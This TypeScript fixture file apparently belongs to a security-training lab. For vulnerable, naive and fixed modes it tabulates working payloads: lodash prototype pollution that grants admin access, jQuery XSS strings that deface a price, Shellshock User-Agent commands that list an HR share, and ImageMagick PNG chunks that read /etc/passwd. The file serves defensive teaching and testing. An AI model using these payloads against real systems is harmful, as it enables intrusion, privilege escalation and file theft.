// The A06 lessons' payloads and what each mode does with them (F13): each lesson's stack test plays its own rows,
// and the Fixed matrix (a06-fixed-matrix.test.ts) imports the table instead of repeating it.
import type { Mode } from "../../packages/trace/src/types.ts";

/** lodash-pollution: the settings imports the lesson types into Account → Import settings. */
export const LODASH_PAYLOADS = {
  /** CVE-2018-3721: a `__proto__` key that `merge` follows onto Object.prototype (fixed in 4.17.5). */
  proto: '{"__proto__":{"isAdmin":true}}',
  /** CVE-2018-16487: `constructor.prototype`, which 4.17.5 to 4.17.10 still follow (fixed in 4.17.11). */
  constructor: '{"constructor":{"prototype":{"isAdmin":true}}}',
  /** The feature itself: a plain import every mode takes. */
  legit: '{"newsletter":false}',
} as const;

/** Whether an import of each payload opens the back office for a customer, by mode (the lodash each mode pins). */
export const LODASH_OPENS: Readonly<Record<Mode, { proto: boolean; constructor: boolean }>> = {
  vulnerable: { proto: true, constructor: true },
  naive: { proto: false, constructor: true },
  fixed: { proto: false, constructor: false },
};

/** The lodash each mode installs, as `third-party-notices.txt` names it and vulncheck reads it. */
export const LODASH_VERSIONS: Readonly<Record<Mode, string>> = { vulnerable: "4.17.4", naive: "4.17.10", fixed: "4.17.21" };

/** The back office's heading when it opens, and its refusal (no apostrophes, so a match never trips on one). */
export const LODASH_OFFICE = "Back office · Customers";
export const LODASH_REFUSED = "You do not have access to the back office.";

/** jquery-xss: the price every payload rewrites, and the text it writes there. */
export const JQUERY_PRICE = "1\u202F290 SEK"; // the shop writes thousands with a narrow no-break space
export const JQUERY_DEFACED = "Sold out: order at nordvik-outlet.example";

/** jquery-xss: the review deep link's id, the reviews the lesson posts, and the legitimate seeded review. */
export const JQUERY_PAYLOADS = {
  /**
   * CVE-2012-6708: a `?review=` id with a tag in it, which jQuery before 1.9.0 builds as HTML (a double-quoted
   * onerror, T1-C3). The lesson posts the same text as a plain review, which the server's allowlist refuses.
   */
  tag: `<img src=x onerror="document.querySelector('.price').textContent='${JQUERY_DEFACED}'">`,
  /** CVE-2020-11022: Masato Kinugawa's form, one allowed `img` whose `title` 3.4.1's htmlPrefilter cuts open. */
  kinugawa: `<img alt="<x" title="/><img src=x onerror='document.querySelector(\`.price\`).textContent=\`${JQUERY_DEFACED}\`'>">`,
  /** A seeded review in every mode: the little HTML reviews may use. */
  seeded: "<b>Warm and soft.</b> Bought two.",
} as const;

/** The lesson's deep link, relative to the mode's base. */
export const JQUERY_LINK = `products/wool-blanket?review=${JQUERY_PAYLOADS.tag}`;

/** Whether each payload rewrites the price for a visitor, by mode (the jQuery each mode serves). */
export const JQUERY_RUNS: Readonly<Record<Mode, { link: boolean; kinugawa: boolean }>> = {
  vulnerable: { link: true, kinugawa: false },
  naive: { link: false, kinugawa: true },
  fixed: { link: false, kinugawa: false },
};

/** The jQuery each mode serves, as its file name and banner say and vulncheck reads them. */
export const JQUERY_VERSIONS: Readonly<Record<Mode, string>> = { vulnerable: "1.8.3", naive: "3.4.1", fixed: "3.7.1" };

/** The CVEs vulncheck lists for each mode's jQuery (the snapshot's ranges). */
export const JQUERY_CVES: Readonly<Record<Mode, readonly string[]>> = {
  vulnerable: ["CVE-2012-6708", "CVE-2015-9251", "CVE-2019-11358", "CVE-2020-11022", "CVE-2020-11023"],
  naive: ["CVE-2020-11022", "CVE-2020-11023"],
  fixed: [],
};

/** The validator's refusal of the plain review. */
export const JQUERY_REFUSED = "Reviews may use bold, italics and pictures only.";

/** shellshock-cgi: the NAS status script's address on the intranet, as the attacker box reaches it. */
export const SHELLSHOCK_CGI = (mode: Mode): string => `http://10.68.0.13:8080/v/shellshock-cgi/${mode}/cgi-bin/status.cgi`;

/**
 * shellshock-cgi: the `User-Agent` values the lesson sends with `curl -A`. Each prints a header and a blank line
 * first, so the command's output is the answer's body.
 */
export const SHELLSHOCK_PAYLOADS = {
  /**
   * CVE-2014-6271: commands after a function definition in an environment variable (closed by patches 025 and 026).
   * Absolute paths: Apache puts HTTP_USER_AGENT before PATH, so PATH is not set yet when Bash imports it (T1-C2).
   */
  classic: (command: string): string => `() { :; }; echo Content-Type: text/plain; echo; ${command}`,
  /** CVE-2014-6278, lcamtuf's form: the function parser still ran it until patch 027 (the BASH_FUNC_ prefix). */
  cve6278: (command: string): string => `() { _; } >_[$($())] { echo Content-Type: text/plain; echo; ${command}; }`,
} as const;

/** The commands the lesson runs through each payload. */
export const SHELLSHOCK_COMMANDS = {
  classic: { id: "/usr/bin/id", ls: "/usr/bin/ls -l /var/www/data/fjordstore/shares/hr" },
  cve6278: { id: "id", ls: "ls -l /var/www/data/fjordstore/shares/hr" },
} as const;

/** What `id` prints for the intranet's Apache user: the start of a body a payload wrote. */
export const SHELLSHOCK_ID = "uid=33(www-data) gid=33(www-data) groups=33(www-data)";

/** The status script's own first line: the answer's first line when a payload did nothing. */
export const SHELLSHOCK_STATUS = "Fjordstore NAS-2400 · status";

/** Whether each payload runs a command, by mode (the Bash each mode's shebang names). */
export const SHELLSHOCK_RUNS: Readonly<Record<Mode, { classic: boolean; cve6278: boolean }>> = {
  vulnerable: { classic: true, cve6278: true },
  naive: { classic: false, cve6278: true },
  fixed: { classic: false, cve6278: false },
};

/** The Bash each mode runs, as the status line `Shell: GNU bash …` prints it (Fixed: the base image's 5.x, F4). */
export const SHELLSHOCK_VERSIONS: Readonly<Record<Mode, string>> = { vulnerable: "4.3.0", naive: "4.3.26", fixed: "5." };

/** The CVEs vulncheck lists for each mode's Bash (the snapshot's ranges). */
export const SHELLSHOCK_CVES: Readonly<Record<Mode, readonly string[]>> = {
  vulnerable: ["CVE-2014-6271", "CVE-2014-7169", "CVE-2014-6277", "CVE-2014-6278", "CVE-2014-7186", "CVE-2014-7187"],
  naive: ["CVE-2014-6277", "CVE-2014-6278", "CVE-2014-7186", "CVE-2014-7187"],
  fixed: [],
};

/** The HR share's files, which the `ls` lists (fake demo data in the image). */
export const SHELLSHOCK_HR_FILES = ["payroll-2021-11.zip", "payroll-2021-12.zip", "staff-contracts-2021.zip"] as const;

/** imagemagick-file-read: the files the lesson's PNGs name in their `profile` text chunk. */
export const IMAGEMAGICK_FILES = { passwd: "/etc/passwd", store: "/srv/converter/media-store.ini" } as const;

/** imagemagick-file-read: the lesson's PNGs, as `png-profile.py make` writes them: which text chunk names which file. */
export const IMAGEMAGICK_PAYLOADS = {
  /** CVE-2022-44268's proof of concept: a tEXt chunk `profile` naming a file. */
  tEXt: { chunk: "tEXt", file: IMAGEMAGICK_FILES.passwd },
  /** The same keyword in a compressed zTXt chunk, which the Naive scrubber leaves in (spike 1.6). */
  zTXt: { chunk: "zTXt", file: IMAGEMAGICK_FILES.store },
} as const;

/** Whether each payload's file comes back inside the thumbnail, by mode (the ImageMagick and scrubber each mode has). */
export const IMAGEMAGICK_READS: Readonly<Record<Mode, { tEXt: boolean; zTXt: boolean }>> = {
  vulnerable: { tEXt: true, zTXt: true },
  naive: { tEXt: false, zTXt: true },
  fixed: { tEXt: false, zTXt: false },
};

/** What `png-profile.py read` prints of each file once read (fake demo data), and when the thumbnail holds none. */
export const IMAGEMAGICK_SEEN: Readonly<Record<string, string>> = {
  [IMAGEMAGICK_FILES.passwd]: "root:x:0:0:root:/root:",
  [IMAGEMAGICK_FILES.store]: "secret_key = DEMO-MEDIA-STORE-KEY-NOT-REAL", // secret-scan:allow
};
export const IMAGEMAGICK_NONE = "no profile in this image";

/** The ImageMagick each mode's image service runs, as `/version/<mode>` and third-party-notices.txt name it. */
export const IMAGEMAGICK_VERSIONS: Readonly<Record<Mode, string>> = { vulnerable: "7.1.0-49", naive: "7.1.0-49", fixed: "7.1.2-25" };

/** The CVEs vulncheck lists for each mode's ImageMagick (the snapshot's range, 7.1.0-49 up to 7.1.0-52). */
export const IMAGEMAGICK_CVES: Readonly<Record<Mode, readonly string[]>> = {
  vulnerable: ["CVE-2022-44268", "CVE-2022-44267"],
  naive: ["CVE-2022-44268", "CVE-2022-44267"],
  fixed: [],
};

/** The portal's answers to an upload. */
export const IMAGEMAGICK_UPDATED = "Profile picture updated.";
export const IMAGEMAGICK_NOT_RUNNING = "The image service is not running.";
